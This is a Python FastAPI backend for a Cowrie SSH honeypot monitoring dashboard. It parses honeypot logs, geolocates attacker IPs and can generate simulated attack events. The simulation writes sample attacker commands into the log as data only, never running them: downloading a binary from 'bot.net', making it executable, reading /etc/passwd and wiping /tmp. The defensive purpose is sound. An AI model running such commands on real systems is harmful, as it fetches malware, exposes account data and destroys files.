#!/usr/bin/env python3
import json
import os
import random
import time
from collections import Counter
from pathlib import Path

import requests
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import FileResponse
from fastapi.staticfiles import StaticFiles

app = FastAPI(title="Cowrie Honeypot SOC Dashboard")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

LOG_FILE = Path(os.getenv("COWRIE_LOG_PATH", "/logs/cowrie.json"))
STATIC_DIR = Path(__file__).parent / "static"

# In-memory GeoIP cache
geo_cache = {}

# Sample IPs for simulation
SAMPLE_ATTACKERS = [
    {"ip": "185.220.101.5", "country": "Germany", "city": "Frankfurt", "lat": 50.1109, "lon": 8.6821},
    {"ip": "45.148.10.92", "country": "Netherlands", "city": "Amsterdam", "lat": 52.3676, "lon": 4.9041},
    {"ip": "112.85.42.18", "country": "China", "city": "Nanjing", "lat": 32.0603, "lon": 118.7969},
    {"ip": "194.26.29.112", "country": "Russia", "city": "Moscow", "lat": 55.7558, "lon": 37.6173},
    {"ip": "198.235.24.8", "country": "United States", "city": "New York", "lat": 40.7128, "lon": -74.0060},
    {"ip": "177.54.148.2", "country": "Brazil", "city": "Sao Paulo", "lat": -23.5505, "lon": -46.6333},
    {"ip": "103.145.13.20", "country": "India", "city": "Mumbai", "lat": 19.0760, "lon": 72.8777},
]


def lookup_geoip(ip: str):
    if not ip or ip in ("127.0.0.1", "localhost") or ip.startswith("100.") or ip.startswith("172."):
        return {"country": "Local/VPN", "city": "Internal", "lat": 51.1657, "lon": 10.4515}
    if ip in geo_cache:
        return geo_cache[ip]
    try:
        r = requests.get(f"http://ip-api.com/json/{ip}?fields=status,country,city,lat,lon", timeout=2)
        if r.status_code == 200:
            d = r.json()
            if d.get("status") == "success":
                geo_cache[ip] = {
                    "country": d.get("country", "Unknown"),
                    "city": d.get("city", "Unknown"),
                    "lat": d.get("lat", 0),
                    "lon": d.get("lon", 0),
                }
                return geo_cache[ip]
    except Exception:
        pass
    geo_cache[ip] = {"country": "Unknown", "city": "Unknown", "lat": 0, "lon": 0}
    return geo_cache[ip]


def parse_logs():
    events = []
    usernames = Counter()
    passwords = Counter()
    commands = Counter()
    ips = set()
    total_logins = 0
    successful_logins = 0

    if LOG_FILE.exists():
        try:
            with open(LOG_FILE, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    line = line.strip()
                    if not line:
                        continue
                    try:
                        ev = json.loads(line)
                        eventid = ev.get("eventid", "")
                        src_ip = ev.get("src_ip", "")
                        if src_ip:
                            ips.add(src_ip)

                        if eventid in ("cowrie.login.success", "cowrie.login.failed"):
                            total_logins += 1
                            u = ev.get("username", "")
                            p = ev.get("password", "")
                            if u:
                                usernames[u] += 1
                            if p:
                                passwords[p] += 1
                            if eventid == "cowrie.login.success":
                                successful_logins += 1

                            events.append({
                                "timestamp": ev.get("timestamp", time.strftime("%Y-%m-%dT%H:%M:%SZ")),
                                "event": "LOGIN_SUCCESS" if eventid == "cowrie.login.success" else "LOGIN_FAIL",
                                "src_ip": src_ip,
                                "username": u,
                                "password": p,
                                "geo": lookup_geoip(src_ip),
                            })
                        elif eventid == "cowrie.command.input":
                            cmd = ev.get("input", "")
                            if cmd:
                                commands[cmd] += 1
                                events.append({
                                    "timestamp": ev.get("timestamp", time.strftime("%Y-%m-%dT%H:%M:%SZ")),
                                    "event": "CMD_INPUT",
                                    "src_ip": src_ip,
                                    "command": cmd,
                                    "geo": lookup_geoip(src_ip),
                                })
                    except json.JSONDecodeError:
                        continue
        except Exception as e:
            print(f"Error reading log file: {e}")

    return {
        "total_attempts": total_logins,
        "successful_logins": successful_logins,
        "unique_ips": len(ips),
        "top_usernames": usernames.most_common(8),
        "top_passwords": passwords.most_common(8),
        "top_commands": commands.most_common(8),
        "recent_events": events[-50:][::-1],
    }


@app.get("/api/stats")
def get_stats():
    return parse_logs()


@app.post("/api/simulate-attack")
def simulate_attack():
    """Generates synthetic Honeypot events so the user can test the UI immediately."""
    LOG_FILE.parent.mkdir(parents=True, exist_ok=True)
    attacker = random.choice(SAMPLE_ATTACKERS)
    user = random.choice(["root", "admin", "ubuntu", "support", "user", "test", "cisco"])
    pwd = random.choice(["123456", "admin", "password", "root123", "qwerty", "toor", "1111"])
    cmd_list = ["uname -a", "cat /etc/passwd", "curl -O http://bot.net/x86", "chmod +x x86", "ps aux", "rm -rf /tmp/*"]

    events = [
        {
            "eventid": "cowrie.login.failed",
            "src_ip": attacker["ip"],
            "src_port": random.randint(40000, 60000),
            "dst_port": 2224,
            "username": user,
            "password": pwd,
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S.000000Z", time.gmtime()),
        },
        {
            "eventid": "cowrie.login.success",
            "src_ip": attacker["ip"],
            "src_port": random.randint(40000, 60000),
            "dst_port": 2224,
            "username": user,
            "password": pwd,
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S.000000Z", time.gmtime()),
        },
        {
            "eventid": "cowrie.command.input",
            "src_ip": attacker["ip"],
            "input": random.choice(cmd_list),
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S.000000Z", time.gmtime()),
        },
    ]

    with open(LOG_FILE, "a", encoding="utf-8") as f:
        for ev in events:
            f.write(json.dumps(ev) + "\n")

    return {"status": "success", "attacker": attacker, "credentials": f"{user}:{pwd}"}


app.mount("/static", StaticFiles(directory=str(STATIC_DIR)), name="static")


@app.get("/")
def serve_index():
    return FileResponse(str(STATIC_DIR / "index.html"))


if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8088)
